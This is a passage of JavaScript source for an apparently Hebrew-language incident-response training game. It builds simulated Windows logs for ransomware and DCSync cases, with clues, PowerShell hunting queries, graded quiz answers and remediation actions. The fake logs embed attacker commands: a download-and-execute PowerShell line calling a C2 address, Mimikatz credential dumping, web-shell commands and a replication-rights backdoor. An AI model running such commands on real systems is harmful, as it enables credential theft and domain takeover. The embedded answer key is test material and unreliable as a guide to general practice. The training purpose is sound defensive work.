    { id: 'call', group: 'comm', label: 'להתקשר לדנה', grade: 'good', cost: 3, reply: 'דנה: "אני בבית מ-18:00, לא התחברתי. לפני יומיים נכנסתי ל-WEB01 לתקן את ה-App Pool, ונראה לי שלא התנתקתי."', why: 'אימות מול האדם מאשר שהחשבון נגנב, ומסביר איך.' },
    { id: 'report', group: 'comm', label: 'הפעלת נוהל אירוע סייבר: הנהלה, ייעוץ משפטי ודיווח (מידע פיננסי הוצא)', grade: 'required', cost: 2, why: 'יש דליפת מידע. זה כבר לא רק אירוע טכני.' },
    { id: 'shutdown', group: 'edr', label: 'כיבוי מיידי של FS01', grade: 'harmful', cost: 2, apply: run => { run.flags.fsDown = true; }, why: 'הכיבוי מוחק ראיות בזיכרון ומשבית את כל העובדים, ולמשימה יש BootTrigger: היא תרוץ ברגע שידליקו את השרת.' },
    { id: 'wipe', group: 'edr', label: 'פרמוט מיידי של WEB01 והתקנה מחדש', grade: 'harmful', cost: 3, why: 'מוחק את הראיות (Web Shell, יומני IIS) לפני שהבנתם מה קרה. קודם אוספים, אחר כך בונים מחדש.' },
  ],
  after(run) {
    const out = [], v = run.v;
    if (!run.didAction('iso-web') && !run.didAction('shell') && !run.didAction('wipe')) out.push({ key: 'shell-back', text: `התוקף חזר דרך help.aspx ב-WEB01 (מ-${v.atk}). ה-Web Shell עדיין שם, והשרת לא בודד.`, events: [run.iisEv('WEB01', 6, { 'cs-uri-stem': '/portal/files/help.aspx', 'cs-uri-query': 'cmd=whoami', 'c-ip': v.atk, 'cs(User-Agent)': 'python-requests/2.31.0' }, 'webshell'), run.iisEv('WEB01', 7, { 'cs-uri-stem': '/portal/files/help.aspx', 'cs-uri-query': 'cmd=net+group+%22Domain+Admins%22+/domain', 'c-ip': v.atk, 'cs(User-Agent)': 'python-requests/2.31.0' }, 'webshell')] });
    if (!off(run, 'dana.levi') && !run.pwdResets('dana.levi') && !run.didAction('iso-web')) out.push({ key: 'dana-back', text: 'dana.levi התחברה ל-DC01 מ-WEB01. החשבון שלה עדיין פעיל עם הסיסמה שנגנבה.', events: [run.ev(4624, 'DC01', 9, NET_NTLM('dana.levi', 'WEB01', '192.168.10.30'))] });
    return out;
  },
  debrief: (v, run) => ({
    verdict: run && run.impact && !run.impact.prevented ? 'ההצפנה רצה ב-00:30. המידע גם הוצא החוצה.' : 'ההצפנה נמנעה, אבל המידע כבר הוצא החוצה.',
    story: [['לפני יומיים', 'dana.levi התחברה ל-WEB01 בשביל תיקון ולא התנתקה.'], [v.T.upload, `Web Shell הועלתה לפורטל הספקים מ-${v.atk}.`], [v.T.lsass, 'SYSTEM ב-WEB01, ו-MiniDump של LSASS: הסיסמה של dana.'], [v.T.dana, 'dana.levi מ-WEB01 ל-FS01 (ADMIN$, C$).'], [v.T.exfil, 'rclone מעתיק את Finance לענן.'], [v.T.payload, `הורדת הכלי המצפין מ-${v.dl}.`], [`${v.T.svc}–${v.T.task}`, 'שירות WinUpdSvc ומשימה מתוזמנת ל-00:30.'], [v.T.clear, 'יומן Security של WEB01 נמחק.'], ['23:46', 'מחיקת עותקי צל: ההתראה.'], ['00:30', run && run.impact ? (run.impact.prevented ? 'המשימה לא רצה.' : 'ההצפנה רצה ב-FS01.') : 'מועד ההצפנה המתוכנן.']],
    lessons: ['מחיקת עותקי צל היא סימן לדקות שלפני הצפנה. מחפשים מיד מה מתוזמן לרוץ: 4698 (משימה) ו-7045 (שירות).', 'בידוד משאיר את השרת דלוק לחקירה. כיבוי מוחק ראיות, ולא עוזר מול BootTrigger.', 'כשמנהל דומיין מתחבר משרת חשוף לאינטרנט, שואלים איך הסיסמה שלו הגיעה לשם: סשנים פתוחים של מנהלים הם מטרה.', 'יומן שנמחק (1102) הוא ממצא בפני עצמו. יומנים אחרים (PowerShell, IIS) שורדים.', 'לפני הצפנה יש בדרך כלל הוצאת מידע. גם אם עצרתם את ההצפנה, יש אירוע דליפה לטפל בו.'],
    mitre: [['T1190', 'Exploit Public-Facing Application'], ['T1505.003', 'Web Shell'], ['T1003.001', 'LSASS Memory'], ['T1021.002', 'SMB/Windows Admin Shares'], ['T1567.002', 'Exfiltration to Cloud Storage'], ['T1105', 'Ingress Tool Transfer'], ['T1569.002', 'Service Execution'], ['T1053.005', 'Scheduled Task'], ['T1070.001', 'Clear Windows Event Logs'], ['T1490', 'Inhibit System Recovery'], ['T1486', 'Data Encrypted for Impact']],
  }),
};

/* ======================================================================== 5. replication without a DC */
const DOMAIN_GUID = '%{5e8b4a52-6f1c-4b8e-9d55-1c7e0a6b8f21}';
const dcsync = {
  id: 'dcsync', n: 5, title: 'שכפול בלי בקר תחום', level: 3, levelLabel: 'מומחים', minutes: 40,
  sub: 'כלל חדש ב-SIEM מתריע על שכפול AD. רוב ההתראות תקינות. אחת לא.',
  alertAt: [11, 20], par: 35,
  vars(r) { return { c2: '203.0.113.' + r.int(150, 199), iso: 'Invoice_' + r.int(10000, 99999) + '.iso' }; },
  brief: v => ({
    from: 'SIEM', channel: 'כלל חדש בניסוי, 11:20',
    text: ['השבוע הוספנו כלל שמתריע כשחשבון שאינו מחשב מבקש שכפול של AD (4662 עם הזכות DS-Replication-Get-Changes-All). הכלל עדיין לא כויל, והיום הוא כבר התריע עשרות פעמים.', 'צריך להבין: מה תקין, מה לא, ואם יש כאן DCSync אמיתי, מה עוד התוקף עשה.'],
    alert: { rule: 'Directory replication requested by a non-computer account', severity: 'גבוהה', host: 'DC01', time: '11:20', details: [['התאמות היום', String(v.matchN)], ['GUID', '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2'], ['מצב הכלל', 'בניסוי, לא מכויל']] },
  }),
  env: v => [['AADC01', 'שרת Entra Connect (סנכרון סיסמאות לענן)'], ['תחנות עבודה', 'לא מעבירות יומנים. אפשר לשאול אותן ישירות'], ['שרתים שמעבירים יומנים', 'DC01, DC02, FS01, MBX2, MBX3, RDS01']],
  build(w, v) {
    const r = w.r; v.T = {};
    w.noise(-2, w.t(13, 0));
    const ronen = w.addUser({ sam: 'ronen.admin', display: 'Ronen (Admin)', ou: 'OU=IT,OU=Staff,DC=corp,DC=local', department: 'IT', title: 'Systems Administrator', admin: true, memberOf: ['Domain Admins', 'IT-Admins'], created: w.t(9, 0, 0, -900), pwdLastSet: w.t(9, 30, 0, -31), lastLogon: w.t(10, 30, 14) });
    const noa = w.user('noa.mizrahi');
    /* yesterday 09:12: noa opens an ISO from a "supplier invoice" mail */
    const ti = w.t(9, 12, 33, -1); v.T.iso = hm(ti);
    w.emit(4688, 'WS-FIN-01', ti, PROC('noa.mizrahi', 'C:\\Windows\\System32\\cmd.exe', `"C:\\Windows\\System32\\cmd.exe" /c start rundll32.exe E:\\data\\upd.dll,DllRegisterServer`, 'C:\\Windows\\explorer.exe'), 'patient0');
    w.emit(4688, 'WS-FIN-01', w.at(ti, 0, 1), PROC('noa.mizrahi', 'C:\\Windows\\System32\\rundll32.exe', 'rundll32.exe E:\\data\\upd.dll,DllRegisterServer', 'C:\\Windows\\System32\\cmd.exe'), 'patient0');
    /* yesterday 15:30: ronen.admin, a Domain Admin, signs in at the finance workstation to install a printer */
    const tr = w.t(15, 30, 12, -1); v.T.tier = hm(tr);
    w.emit(4768, 'DC01', w.at(tr, 0, -2), { TargetUserName: 'ronen.admin', ServiceName: 'krbtgt', ServiceSid: w.sid('krbtgt'), TicketOptions: '0x40810010', Status: '0x0', TicketEncryptionType: '0x12', PreAuthType: '2', IpAddress: '192.168.30.50' }, 'tiering');
    w.emit(4769, 'DC01', w.at(tr, 0, -1), { TargetUserName: 'ronen.admin@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: 'WS-FIN-01$', ServiceSid: w.sid('WS-FIN-01$'), TicketOptions: '0x40810000', TicketEncryptionType: '0x12', IpAddress: '192.168.30.50', Status: '0x0', LogonGuid: IR.guid(r), TransmittedServices: '-' }, 'tiering');
    w.emit(4624, 'WS-FIN-01', tr, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'WS-FIN-01$', SubjectLogonId: '0x3e7', TargetUserName: 'ronen.admin', LogonType: '2', LogonProcessName: 'User32 ', AuthenticationPackageName: 'Negotiate', WorkstationName: 'WS-FIN-01', ProcessName: 'C:\\Windows\\System32\\svchost.exe', IpAddress: '127.0.0.1', IpPort: '0', ElevatedToken: '%%1842' }, 'tiering');
    w.emit(4688, 'WS-FIN-01', w.at(tr, 2), PROC('ronen.admin', 'C:\\Windows\\System32\\rundll32.exe', 'rundll32.exe printui.dll,PrintUIEntry /ia /m "HP Universal Printing PCL 6" /f "\\\\FS01\\IT\\Drivers\\HP-UPD\\hpcu270u.inf"', 'C:\\Windows\\System32\\cmd.exe'), 'tiering');
    /* today 10:12: the attacker on WS-FIN-01 reads credentials from memory */
    const tm = w.t(10, 12, 40); v.T.mimi = hm(tm);
    w.emit(4104, 'WS-FIN-01', tm, SB(`IEX (New-Object Net.WebClient).DownloadString('http://${v.c2}/i.ps1'); Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords" "exit"'`, r), 'patient0');
    /* 10:30: ronen.admin's hash, from WS-FIN-01, over NTLM */
    const tp = w.t(10, 30, 14); v.T.pth = hm(tp);
    w.emit(4776, 'DC01', w.at(tp, 0, -1), { TargetUserName: 'ronen.admin', Workstation: 'WS-FIN-01', Status: '0x0' }, 'pth');
    w.emit(4624, 'DC01', tp, NET_NTLM('ronen.admin', 'WS-FIN-01', '192.168.30.50'), 'pth');
    w.emit(4672, 'DC01', tp, { SubjectUserName: 'ronen.admin', PrivilegeList: DA_PRIVS });
    /* 10:31: replication rights for noa.mizrahi on the domain root */
    const ta = w.t(10, 31, 2); v.T.acl = hm(ta);
    const corr = IR.guid(r);
    const sdOld = 'O:BAG:BAD:AI(OA;;CR;1131f6aa-9c07-11d1-f79f-00c04fc2dcd2;;ED)(OA;;CR;1131f6ad-9c07-11d1-f79f-00c04fc2dcd2;;ED)(OA;;CR;1131f6ad-9c07-11d1-f79f-00c04fc2dcd2;;' + w.sid(IR.MSOL) + ')(A;;RPLCLORC;;;AU)(A;CI;GA;;;DA)';
    const sdNew = sdOld.replace('(A;;RPLCLORC;;;AU)', `(OA;;CR;1131f6aa-9c07-11d1-f79f-00c04fc2dcd2;;${noa.sid})(OA;;CR;1131f6ad-9c07-11d1-f79f-00c04fc2dcd2;;${noa.sid})(A;;RPLCLORC;;;AU)`);
    const base = { OpCorrelationID: corr, AppCorrelationID: '-', SubjectUserName: 'ronen.admin', DSName: 'corp.local', DSType: '%%14676', ObjectDN: 'DC=corp,DC=local', ObjectGUID: '{5e8b4a52-6f1c-4b8e-9d55-1c7e0a6b8f21}', ObjectClass: 'domainDNS', AttributeLDAPDisplayName: 'nTSecurityDescriptor', AttributeSyntaxOID: '2.5.5.15' };
    w.emit(5136, 'DC01', ta, Object.assign({}, base, { AttributeValue: sdOld, OperationType: '%%14675' }), 'acl');
    w.emit(5136, 'DC01', ta, Object.assign({}, base, { AttributeValue: sdNew, OperationType: '%%14674' }), 'acl');
    v.sdNew = sdNew;
    /* 10:41: DCSync as noa.mizrahi */
    const td = w.t(10, 41, 37); v.T.sync = hm(td);
    w.emit(4624, 'DC01', w.at(td, 0, -1), NET_KRB('noa.mizrahi', '192.168.30.50'));
    for (const g of ['{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}', '{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}']) w.emit(4662, 'DC01', td, { SubjectUserName: 'noa.mizrahi', ObjectServer: 'DS', ObjectType: '%{19195a5b-6da0-11d0-afd3-00c04fd930c9}', ObjectName: DOMAIN_GUID, OperationType: 'Object Access', HandleId: '0x0', AccessList: '%%7688', AccessMask: '0x100', Properties: `%%7688\n\t\t${g}\n\t{19195a5b-6da0-11d0-afd3-00c04fd930c9}`, AdditionalInfo: '-', AdditionalInfo2: '' }, 'dcsync');
    noa.lastLogon = w.at(td, 0, -1);
    /* 11:02: a forged TGT for Administrator: service tickets with no TGT before them, and a lower-case domain */
    const tg = w.t(11, 2, 10); v.T.golden = hm(tg);
    w.emit(4769, 'DC01', tg, { TargetUserName: 'Administrator@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: 'FS01$', ServiceSid: w.sid('FS01$'), TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: '192.168.30.50', Status: '0x0', LogonGuid: IR.guid(r), TransmittedServices: '-' }, 'golden');
    const lidF = IR.hex(r, 7);
    w.emit(4624, 'FS01', w.at(tg, 0, 2), Object.assign(NET_KRB('Administrator', '192.168.30.50', 'corp.local'), { TargetLogonId: lidF }), 'golden');
    w.emit(5140, 'FS01', w.at(tg, 0, 4), { SubjectUserName: 'Administrator', SubjectDomainName: 'corp.local', SubjectLogonId: lidF, ObjectType: 'File', IpAddress: '192.168.30.50', ShareName: '\\\\*\\C$', ShareLocalPath: '\\??\\C:\\', AccessMask: '0x1', AccessList: '%%4416' }, 'fsaccess');
    w.emit(5140, 'FS01', w.at(tg, 1, 20), { SubjectUserName: 'Administrator', SubjectDomainName: 'corp.local', SubjectLogonId: lidF, ObjectType: 'File', IpAddress: '192.168.30.50', ShareName: '\\\\*\\Finance', ShareLocalPath: '\\??\\E:\\Shares\\Finance', AccessMask: '0x1', AccessList: '%%4416' }, 'fsaccess');
    const t2 = w.t(11, 4, 33);
    w.emit(4769, 'DC01', t2, { TargetUserName: 'Administrator@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: 'DC01$', ServiceSid: w.sid('DC01$'), TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: '192.168.30.50', Status: '0x0', LogonGuid: IR.guid(r), TransmittedServices: '-' }, 'golden');
    w.emit(4624, 'DC01', w.at(t2, 0, 1), NET_KRB('Administrator', '192.168.30.50', 'corp.local'), 'golden');
    w.emit(4672, 'DC01', w.at(t2, 0, 1), { SubjectUserName: 'Administrator', SubjectDomainName: 'corp.local', PrivilegeList: DA_PRIVS });
    /* what the SIEM rule matched today: 4662 with Get-Changes-All by an account that is not a computer */
    v.matchN = w.events.filter(e => e.id === 4662 && e.time >= w.t(0, 0) && e.time <= w.t(11, 20) && !/\$$/.test(e.data.SubjectUserName) && /1131f6ad/i.test(e.data.Properties)).length;
  },
  clues: [
    { key: 'dcsync', lane: 'credential-access', title: 'DCSync', mitre: ['T1003.006', 'OS Credential Dumping: DCSync'], agg: true,
      text: v => `רוב ההתראות הן של ${IR.MSOL}, חשבון הסנכרון של Entra Connect, כל חצי שעה. אבל ב-${v.T.sync} גם noa.mizrahi, סמנכ"לית הכספים, ביקשה שכפול עם DS-Replication-Get-Changes-All (1131f6ad) מ-192.168.30.50. זה DCSync: שאיבת ה-Hash של כל הסיסמאות בדומיין.`,
      hint1: 'מי בדיוק מבקש שכפול? קבצו את אירועי 4662 לפי החשבון (השדה השני, Properties[1]). חשבונות שמסתיימים ב-$ הם מחשבים.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4662} | Where-Object { $_.Properties[1].Value -notmatch '\\$$' } | Group-Object { $_.Properties[1].Value } -NoElement" },
    { key: 'acl', lane: 'persistence', title: 'מי נתן לה את ההרשאה', mitre: ['T1222.001', 'Permissions Modification'],
      text: v => `ב-${v.T.acl} ronen.admin שינה את nTSecurityDescriptor של DC=corp,DC=local (5136) והוסיף ל-SID של noa.mizrahi את שתי זכויות השכפול (1131f6aa ו-1131f6ad). דלת אחורית שקטה: היא נשארת גם אחרי איפוס הסיסמה של ronen.`,
      hint1: 'למשתמשת רגילה אין זכות שכפול. מישהו שינה את ההרשאות על שורש הדומיין: Directory Service Changes, אירוע 5136.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=5136} | Format-List TimeCreated, Message" },
    { key: 'pth', lane: 'lateral-movement', title: 'ronen.admin מתחנה של כספים', mitre: ['T1550.002', 'Pass the Hash'],
      text: v => `ב-${v.T.pth} ronen.admin התחבר ל-DC01 ב-NTLM מ-WS-FIN-01 (192.168.30.50), דקה לפני שינוי ההרשאות. מנהל דומיין, מתחנה של כספים, ב-NTLM: ה-Hash שלו בשימוש.`,
      hint1: 'מאיפה ronen.admin עבד כששינה את ההרשאות? חפשו את הכניסות שלו ל-DC01, ושימו לב לחבילת האימות.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4624; Data='ronen.admin'} | Format-Table TimeCreated, MachineName, @{n='Type';e={$_.Properties[8].Value}}, @{n='Auth';e={$_.Properties[10].Value}}, @{n='From';e={$_.Properties[11].Value}}, @{n='IP';e={$_.Properties[18].Value}} -AutoSize" },
    { key: 'tiering', lane: 'cause', title: 'איך ה-Hash הגיע לשם', mitre: null,
      text: v => `אתמול ב-${v.T.tier} ronen.admin, מנהל דומיין, התחבר אינטראקטיבית ל-WS-FIN-01 כדי להתקין מדפסת ולא התנתק. פרטי ההזדהות שלו נשארו בזיכרון של תחנה שכבר הייתה בידי התוקף.`,
      hint1: 'איך ה-Hash של ronen.admin הגיע לתחנה של noa? מתי הוא התחבר אליה? (גם DC01 רושם בקשות כרטיס ממנה)',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4768,4769} | Where-Object { $_.Properties[0].Value -match 'ronen' } | Select-Object TimeCreated, Id, @{n='IP';e={ if ($_.Id -eq 4768) { $_.Properties[9].Value } else { $_.Properties[6].Value } }}" },
    { key: 'golden', lane: 'privilege-escalation', title: 'כרטיס מזויף', mitre: ['T1558.001', 'Golden Ticket'],
      text: v => `ב-${v.T.golden} Administrator קיבל כרטיסי שירות (4769, RC4) מ-192.168.30.50 בלי שום בקשת TGT (4768) לפניהם, ובכניסות שלו ב-FS01 וב-DC01 שדה הדומיין הוא "corp.local", השם המלא, במקום שם ה-NetBIOS "CORP" שמופיע בכל כניסה רגילה. אחרי DCSync התוקף מחזיק את ה-Hash של krbtgt ומזייף TGT: Golden Ticket.`,
      hint1: 'אחרי DCSync, מה עשו עם ה-Hash? חפשו את הפעילות של Administrator: האם יש TGT לפני כרטיסי השירות, ומה כתוב בשדה הדומיין?',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4624; Data='Administrator'} | Select-Object TimeCreated, MachineName, @{n='Domain';e={$_.Properties[6].Value}}, @{n='IP';e={$_.Properties[18].Value}}" },
    { key: 'patient0', lane: 'execution', title: 'התחנה של noa', mitre: ['T1003.001', 'LSASS Memory'],
      text: v => `ב-WS-FIN-01: אתמול ב-${v.T.iso} קובץ ISO הריץ rundll32 עם DLL מתוכו, והיום ב-${v.T.mimi} רץ Invoke-Mimikatz sekurlsa::logonpasswords. משם יצא ה-Hash של ronen.admin.`,
      hint1: 'מה קרה ב-WS-FIN-01 עצמה? היא לא מעבירה יומנים, אבל אפשר לשאול אותה ישירות.',
      hint2: "Get-WinEvent -ComputerName WS-FIN-01 -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} | Format-List TimeCreated, Message" },
    { key: 'fsaccess', lane: 'collection', title: 'מה עשו עם זה', mitre: ['T1039', 'Data from Network Shared Drive'],
      text: v => `עם הכרטיס המזויף Administrator פתח ב-FS01 את C$ ואת Finance מ-192.168.30.50.`,
      hint1: 'לאילו שיתופים Administrator ניגש עם הכרטיס המזויף?',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=5140; Data='Administrator'} | Format-List TimeCreated, MachineName, Message" },
  ],
  findings: v => [
    { id: 'msol', q: `מה עושה החשבון ${IR.MSOL}?`, opts: ['תוקף שמתחזה', 'חשבון הסנכרון של Entra Connect: מבקש שכפול באופן לגיטימי כדי לסנכרן Hash של סיסמאות לענן', 'חשבון גיבוי', 'בקר תחום'], ans: 1, explain: 'זה כתוב גם בתיאור שלו ב-AD. הוא מתחבר מ-AADC01 כל חצי שעה. כלל שמתריע עליו צריך החרגה, לא כיבוי.' },
    { id: 'right', q: 'למה noa.mizrahi יכלה לבצע DCSync?', opts: ['היא Domain Admin', 'ronen.admin (עם Hash גנוב) הוסיף לה את זכויות השכפול ב-ACL של הדומיין', 'באג ב-AD', 'היא חברה ב-Enterprise Admins'], ans: 1, explain: '5136 על DC=corp,DC=local עם ה-SID שלה ושני ה-GUID של השכפול.' },
    { id: 'golden', q: 'מה מעיד על Golden Ticket? (סמנו הכל)', multi: true, opts: ['כרטיסי שירות ל-Administrator בלי TGT לפניהם', 'שדה הדומיין בכניסות של Administrator הוא corp.local ולא CORP', 'הצפנת AES', 'כניסה בשעות העבודה'], ans: [0, 1], explain: 'TGT מזויף נוצר מחוץ לבקר התחום, לכן אין 4768. כלי הזיוף כותבים את שם הדומיין כפי שהוקלד ביצירת הכרטיס, ולכן הוא שונה משם ה-NetBIOS שבקר התחום כותב.' },
    { id: 'how', q: 'איך הגיע ה-Hash של ronen.admin לתוקף?', opts: ['פישינג ישיר לרונן', 'הוא התחבר עם חשבון Domain Admin לתחנה של כספים שכבר הייתה נגועה, והתוקף שאב אותו מ-LSASS', 'Kerberoasting', 'ניחוש'], ans: 1, explain: 'זו בדיוק הבעיה ש-Tiering פותר: חשבון של מנהל דומיין לא נכנס לתחנות משתמשים.' },
    { id: 'krbtgt', q: 'מה סדר הפעולות הנכון לגבי krbtgt?', opts: ['לאפס פעמיים ברצף, מיד', 'לאפס פעם אחת, לחכות לשכפול ולפחות לאורך חיי TGT (10 שעות), ואז לאפס שוב', 'לא צריך לאפס', 'למחוק ולהקים מחדש'], ans: 1, explain: 'בקר התחום מקבל כרטיסים שנחתמו גם בסיסמה הקודמת של krbtgt. איפוס אחד לא מבטל את ה-Golden Ticket, ושני איפוסים ברצף שוברים אימות בכל הארגון.' },
  ],
  actions: (v, run) => [
    { id: 'acl', group: 'ad', label: 'הסרת זכויות השכפול של noa.mizrahi מה-ACL של DC=corp,DC=local', grade: 'required', cost: 3, apply: run => { const base = { OpCorrelationID: IR.guid(run.w.r), AppCorrelationID: '-', SubjectUserName: IR.ANALYST.sam, DSName: 'corp.local', DSType: '%%14676', ObjectDN: 'DC=corp,DC=local', ObjectGUID: '{5e8b4a52-6f1c-4b8e-9d55-1c7e0a6b8f21}', ObjectClass: 'domainDNS', AttributeLDAPDisplayName: 'nTSecurityDescriptor', AttributeSyntaxOID: '2.5.5.15' }; run.addEvent(run.ev(5136, 'DC01', 0, Object.assign({}, base, { AttributeValue: run.v.sdNew, OperationType: '%%14675' }))); }, reply: 'שתי הזכויות הוסרו (dsacls). ב-DC01 נרשם 5136.', why: 'הדלת האחורית שנשארת גם אחרי שמאפסים את כל הסיסמאות.' },
    { id: 'krb1', group: 'ps', label: 'איפוס ראשון של krbtgt', cmd: PWD('krbtgt'), check: run => run.pwdResets('krbtgt') >= 1, grade: 'required', why: 'ה-Hash של krbtgt נגנב. בלי איפוס, התוקף מזייף כרטיסים לנצח.' },
    { id: 'krb2', group: 'comm', label: 'לתזמן איפוס שני של krbtgt בעוד 10 שעות, אחרי בדיקת שכפול (repadmin /replsummary)', grade: 'required', cost: 1, why: 'רק אחרי האיפוס השני גם הסיסמה הקודמת לא תקפה, וה-Golden Ticket מת.' },
    { id: 'krb2now', group: 'ps', label: 'איפוס שני ומיידי של krbtgt', cmd: PWD('krbtgt') + '   # פעם שנייה, מיד', check: run => run.pwdResets('krbtgt') >= 2, grade: 'harmful', why: 'לפני שהאיפוס הראשון שוכפל לכל בקרי התחום, איפוס שני פוסל כרטיסים תקינים בכל הארגון ומפיל אימות.' },
    { id: 'ronen', group: 'ps', label: 'איפוס הסיסמה של ronen.admin', cmd: PWD('ronen.admin'), check: run => run.pwdResets('ronen.admin') > 0, grade: 'required', why: 'ה-Hash שלו גנוב. איפוס מבטל אותו.' },
    { id: 'noa', group: 'ps', label: 'איפוס הסיסמה של noa.mizrahi', cmd: PWD('noa.mizrahi'), check: run => run.pwdResets('noa.mizrahi') > 0, grade: 'required', why: 'החשבון שלה בשימוש התוקף, מתחנה נגועה.' },
    { id: 'iso', group: 'edr', label: 'בידוד WS-FIN-01', grade: 'required', cost: 2, why: 'משם התוקף פועל. עד האיפוס השני של krbtgt, זה מה שעוצר את הכרטיס המזויף.' },
    { id: 'admin', group: 'ps', label: 'איפוס הסיסמה של Administrator', cmd: PWD('Administrator'), check: run => run.pwdResets('Administrator') > 0, grade: 'good', why: 'אחרי DCSync כל ה-Hash-ים בדומיין גלויים. מתחילים מהחשבונות החזקים.' },
    { id: 'block', group: 'net', label: `חסימת ${v.c2} בחומת האש`, grade: 'good', cost: 1, why: 'שרת השליטה של התוקף.' },
    { id: 'tier', group: 'comm', label: 'מדיניות: חשבונות Domain Admin לא נכנסים לתחנות (Tiering, Protected Users, LAPS)', grade: 'good', cost: 1, why: 'זה שורש הבעיה: ה-Hash של מנהל דומיין ישב בתחנה של משתמשת.' },
    { id: 'tune', group: 'comm', label: `לכייל את הכלל: להחריג את ${IR.MSOL} מ-AADC01, להשאיר התראה על כל חשבון אחר`, grade: 'good', cost: 1, why: 'כלל רועש נכבה בסוף. החרגה מדויקת שומרת עליו שימושי.' },
    { id: 'msol', group: 'ps', label: `השבתת ${IR.MSOL}`, cmd: `Disable-ADAccount -Identity ${IR.MSOL}`, check: run => off(run, IR.MSOL), grade: 'harmful', why: 'זה חשבון הסנכרון של Entra Connect. השבתה עוצרת את הסנכרון לענן ואת הכניסה לשירותי הענן, ולא נוגעת בתוקף.' },
    { id: 'dis-noa', group: 'ps', label: 'השבתת noa.mizrahi', cmd: 'Disable-ADAccount -Identity noa.mizrahi', check: run => off(run, 'noa.mizrahi'), grade: 'neutral', why: 'אפשרי לזמן קצר, אבל היא קורבן. איפוס סיסמה ובידוד התחנה מספיקים.' },
  ],
  after(run) {
    if (run.didAction('iso')) return [];
    const evs = [run.ev(4769, 'DC01', 6, { TargetUserName: 'Administrator@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: 'DC01$', ServiceSid: run.w.sid('DC01$'), TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: '192.168.30.50', Status: '0x0', LogonGuid: IR.guid(run.w.r), TransmittedServices: '-' }, 'golden'), run.ev(4624, 'DC01', 6.2, NET_KRB('Administrator', '192.168.30.50', 'corp.local'), 'golden')];
    const text = run.pwdResets('krbtgt') ? 'הכרטיס המזויף שוב בשימוש מ-WS-FIN-01. איפוס אחד של krbtgt לא מספיק: בקר התחום עדיין מקבל את הסיסמה הקודמת, והתחנה לא בודדה.' : 'הכרטיס המזויף שוב בשימוש מ-WS-FIN-01: krbtgt לא אופס והתחנה לא בודדה.';
    return [{ key: 'golden-back', text, events: evs }];
  },
  debrief: v => ({
    verdict: 'פריצה עמוקה: DCSync, דלת אחורית ב-ACL ו-Golden Ticket.',
    story: [[`אתמול ${v.T.iso}`, `noa.mizrahi פתחה ${v.iso}. rundll32 הריץ DLL מתוכו.`], [`אתמול ${v.T.tier}`, 'ronen.admin (Domain Admin) התחבר ל-WS-FIN-01 להתקנת מדפסת.'], [v.T.mimi, 'Mimikatz ב-WS-FIN-01: ה-Hash של ronen.admin.'], [v.T.pth, 'Pass-the-Hash: ronen.admin ל-DC01 ב-NTLM.'], [v.T.acl, 'זכויות שכפול ל-noa.mizrahi על שורש הדומיין.'], [v.T.sync, 'DCSync כ-noa.mizrahi: כל ה-Hash-ים, כולל krbtgt.'], [v.T.golden, 'Golden Ticket ל-Administrator: FS01 ו-DC01.'], ['11:20', 'הכלל החדש מתריע.']],
    lessons: ['DCSync מזוהה ב-4662 עם 1131f6ad (Get-Changes-All) מחשבון שאינו בקר תחום. Entra Connect הוא החריג הלגיטימי, ומחריגים אותו בדיוק.', 'הרשאות על אובייקטים ב-AD הן מקום מצוין להסתתר: 5136 על nTSecurityDescriptor שווה בדיקה בכל פעם.', 'Golden Ticket: כרטיסי שירות בלי TGT לפניהם, ושדות חריגים, כמו שם דומיין מלא במקום שם ה-NetBIOS.', 'krbtgt מאפסים פעמיים, עם המתנה ביניהן. אחת לא מספיקה, שתיים ברצף שוברות.', 'שורש הבעיה הוא חשבון מנהל דומיין שנכנס לתחנת משתמש. Tiering מונע את כל השרשרת.'],
    mitre: [['T1566.001', 'Spearphishing Attachment'], ['T1218.011', 'Rundll32'], ['T1003.001', 'LSASS Memory'], ['T1550.002', 'Pass the Hash'], ['T1222.001', 'Permissions Modification'], ['T1003.006', 'DCSync'], ['T1558.001', 'Golden Ticket'], ['T1039', 'Data from Network Shared Drive']],
  }),
};

IR.CASES = [lockout, spray, roast, ransom, dcsync];
IR.caseById = id => IR.CASES.find(c => c.id === id) || null;
})(typeof window !== 'undefined' ? window : globalThis);
